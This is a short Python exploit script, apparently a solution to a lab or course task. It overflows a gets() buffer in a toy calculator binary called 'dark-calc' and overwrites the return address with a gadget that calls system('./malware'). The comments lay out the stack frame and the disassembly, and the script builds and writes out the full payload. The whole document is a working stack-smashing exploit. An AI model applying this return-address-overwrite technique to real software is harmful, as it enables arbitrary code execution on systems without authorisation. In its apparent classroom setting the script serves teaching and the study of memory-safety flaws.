#!/usr/bin/env python3
"""Task 1: execute ./malware via a stack-based buffer overflow in dark-calc.

Layout of input()'s stack frame:

    [rbp-0x10 .. rbp-0x01]  expression[16]   (the gets() destination)
    [rbp      .. rbp+0x07]  saved rbp        (8 bytes, clobbered)
    [rbp+0x08 .. rbp+0x0f]  return address   (8 bytes, the target we control)

gets() has no length check, so we can write past expression[] and overwrite
the return address.  input() then runs ``strcpy(command_buf, expression)``,
so whatever string we put at the start of expression[] ends up in the global
command_buf (0x6030d0).

We make command_buf = "./malware" and overwrite the return address with
0x401a6b, which is inside eval():

    401a6b:  bf d0 30 60 00   mov    edi,0x6030d0   ; rdi = command_buf
    401a70:  e8 6b fd ff ff   call   4017e0 <system@plt>

This skips eval()'s string-wrapping (memmove/memcpy) and calls
system("./malware") directly, so the malware shell script runs as a child of
dark-calc and reports the detonation.
"""
import sys

command = b"./malware"

# 0x401a6b: mov edi, 0x6030d0 ; call system@plt  (inside eval)
ret_addr = 0x401A6B

payload = command + b"\x00"          # "./malware" + NUL so strcpy stops here
payload = payload.ljust(16, b"\x90")  # fill expression[16] up to saved rbp
payload += b"\x90" * 8               # saved rbp (clobbered, never used)
payload += ret_addr.to_bytes(8, "little")  # return address -> system(cmd)

sys.stdout.buffer.write(payload)
